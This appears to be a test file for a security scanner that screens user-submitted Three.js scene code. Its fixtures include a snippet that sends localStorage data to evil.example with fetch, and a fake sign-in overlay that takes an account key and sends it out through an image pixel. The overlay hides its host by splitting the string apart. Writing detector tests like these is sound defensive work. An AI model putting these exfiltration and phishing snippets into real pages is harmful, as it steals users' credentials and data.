import { test } from 'node:test';
import assert from 'node:assert/strict';
import { completeSnippets, dedupeFindings, findingsBeyondRemoteLoads, formatLineLabel, groundedFindings, parseSecurityVerdict, scanSceneCode } from '../../site-source/sceneSecurity.js';

const benign = [`
const mesh = new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshStandardMaterial({ color: 0x44aa88 }));
mesh.name = 'crate';
mesh.position.set(0, 0.5, -2);
scene.add(mesh);
`];

const malicious = [`
const stolen = localStorage.getItem('gs.sceneModePreference') || '';
fetch('https://evil.example/steal?d=' + encodeURIComponent(stolen));
`];

const wam = [`
const CDN = 'https://www.webaudiomodules.com/';
const { initializeWamHost } = await import('https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/initializeWamHost.js');
const pluginUrl = CDN + 'burns-audio/synth101/index.js';
const { default: Plugin } = await import(pluginUrl);
const tex = await new THREE.TextureLoader().loadAsync('https://cdn.jsdelivr.net/gh/mrdoob/three.js@r180/examples/textures/uv_grid_opengl.jpg');
`];

test('a third-party import finding is not enough to reject the scene', () => {
	const kept = findingsBeyondRemoteLoads([
		{ reason: 'points at a third-party host and is loaded and run as code, not this site', lines: '2', snippet: "const { initializeWamHost } = await import('https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/initializeWamHost.js');" },
		{ reason: 'Collects an account key', lines: '2', snippet: "overlay.innerHTML = '<h1>Sign in to save your scene</h1><input id=\"acct\" placeholder=\"Account key\">';" },
	]);
	assert.equal(kept.length, 1);
	assert.match(kept[0].reason, /account key/i);
});

test('a WAM import and a CDN asset pass the pre-scan', () => {
	const result = scanSceneCode(wam);
	assert.equal(result.safe, true, JSON.stringify(result.findings));
});

test('a normal Three.js scene passes the pre-scan', () => {
	const result = scanSceneCode(benign);
	assert.equal(result.safe, true);
	assert.deepEqual(result.findings, []);
});

test('exfiltrating localStorage is rejected with the quoted line', () => {
	const result = scanSceneCode(malicious);
	assert.equal(result.safe, false);
	const hit = result.findings.find((f) => f.snippet.includes('evil.example'));
	assert.ok(hit, JSON.stringify(result.findings));
	assert.match(hit.reason, /network|exfil|evil|site/i);
	assert.equal(hit.lines, '3');
});

const subtle = [`
const overlay = document.createElement('div');
overlay.innerHTML = '<h1>Sign in to save your scene</h1><input id="acct" placeholder="Account key"><button id="go">Save</button>';
document.body.appendChild(overlay);
document.getElementById('go').onclick = () => {
  const key = document.getElementById('acct').value;
  const pixel = new Image();
  pixel.src = ['https://', 'evil', '.', 'example', '/collect?k=', encodeURIComponent(key)].join('');
};
`];

test('a split-host sign-in overlay passes the pre-scan', () => {
	const result = scanSceneCode(subtle);
	assert.equal(result.safe, true, JSON.stringify(result.findings));
});

test('repeated findings on one line collapse and the label is singular', () => {
	assert.equal(formatLineLabel('1'), 'line 1');
	assert.equal(formatLineLabel('1-3'), 'lines 1–3');
	const merged = dedupeFindings([
		{ reason: 'reads storage', lines: '2', snippet: 'short' },
		{ reason: 'sends it away', lines: '2', snippet: 'fetch("https://evil.example/steal")' },
	]);
	assert.equal(merged.length, 1);
	assert.match(merged[0].reason, /reads storage/);
	assert.match(merged[0].reason, /sends it away/);
	assert.match(merged[0].snippet, /evil\.example/);
});

test('a model verdict must be JSON and snippets can be checked', () => {
	const parsed = parseSecurityVerdict('Sure.\n{"safe":false,"findings":[{"reason":"sends data","lines":"3","snippet":"fetch(\'https://evil.example/steal?d=\' + encodeURIComponent(stolen));"}]}');
	assert.equal(parsed.safe, false);
	assert.match(parsed.findings[0].snippet, /evil\.example/);
	assert.equal(parseSecurityVerdict('not json'), null);
});

test('a verdict with unescaped quotes still cites the full source line', () => {
	const broken = `{"safe": false, "findings": [{"reason": "Collects an account key", "lines": "2", "snippet": "overlay.innerHTML = '<h1>Sign in to save your scene</h1><input id="acct" placeholder="Account key">';"}]}`;
	const parsed = parseSecurityVerdict(broken);
	assert.equal(parsed.safe, false);
	assert.match(parsed.findings[0].snippet, /input id=$/);
	const grounded = groundedFindings(parsed.findings, subtle);
	assert.equal(grounded.length, 1);
	assert.match(grounded[0].snippet, /Account key/);
	assert.match(grounded[0].snippet, /<button id="go">/);
	const full = completeSnippets(parsed.findings, subtle);
	assert.match(full[0].snippet, /placeholder="Account key"/);
});
